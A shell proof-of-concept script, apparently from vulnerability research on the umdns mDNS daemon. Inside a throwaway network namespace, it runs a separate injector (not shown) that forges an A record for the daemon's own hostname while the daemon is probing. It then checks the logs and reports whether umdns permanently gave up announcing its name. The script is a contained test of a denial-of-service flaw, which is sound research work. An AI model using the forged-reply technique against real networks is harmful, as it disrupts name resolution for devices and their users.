#!/bin/sh
# F2 PoC: a forged A-record for umdns's own hostname during the probe window makes
# umdns give up announcing its name forever (RFC6762 8.1 says it must rename).
# Arg1 = umdns binary. Prints VERDICT.
set -u
UMDNS=$1
NS=umdnsf2
UBUSD=$HOME/aob/ubus/b/ubusd
export LD_LIBRARY_PATH=$HOME/aob/libubox/b:$HOME/aob/ubus/b
export ASAN_OPTIONS=detect_leaks=0:abort_on_error=0:exitcode=0
R="sudo ip netns exec $NS"
HOST=$(hostname)
sudo ip netns pids $NS 2>/dev/null | xargs -r sudo kill -9 2>/dev/null
sudo ip netns del $NS 2>/dev/null; sudo rm -f /var/run/ubus/ubus.sock
sudo ip netns add $NS
$R ip link set lo up
$R ip link add d0 type dummy; $R ip addr add 10.9.9.1/24 dev d0; $R ip link set d0 up
$R sh -c "LD_LIBRARY_PATH=$LD_LIBRARY_PATH $UBUSD >/tmp/ubusd2.log 2>&1 </dev/null &"; sleep 1
# start umdns, then inject forged A for our hostname during the probe window
$R sh -c "LD_LIBRARY_PATH=$LD_LIBRARY_PATH ASAN_OPTIONS=$ASAN_OPTIONS $UMDNS -d -i d0 >/tmp/f2_umdns.log 2>&1 &"
sleep 1
$R python3 $HOME/aob/umdns-real/inject_a.py "$HOST" 10.9.9.1 20 >/tmp/inj.log 2>&1
echo "[inject] $(cat /tmp/inj.log)"
sleep 4
GAVEUP=$(grep -c "already exists. stopping announce" /tmp/f2_umdns.log 2>/dev/null)
ANN=$(grep -c "A <- A $HOST" /tmp/f2_umdns.log 2>/dev/null)
echo "[observe] gaveup_msgs=$GAVEUP  self_A_announce_lines=$ANN"
grep -aE "already exists|stopping announce" /tmp/f2_umdns.log | head -2 | sed "s/^/   /"
echo "METRIC self_announce $ANN"
echo "METRIC gaveup $GAVEUP"
echo "----"
if [ "$ANN" -lt 1 ]; then
  echo "VERDICT: VULN (umdns gave up its name permanently on a single forged reply)"
else
  echo "VERDICT: OK (umdns kept announcing / renamed instead of giving up)"
fi
sudo ip netns pids $NS 2>/dev/null | xargs -r sudo kill -9 2>/dev/null
sudo ip netns del $NS 2>/dev/null; sudo rm -f /var/run/ubus/ubus.sock
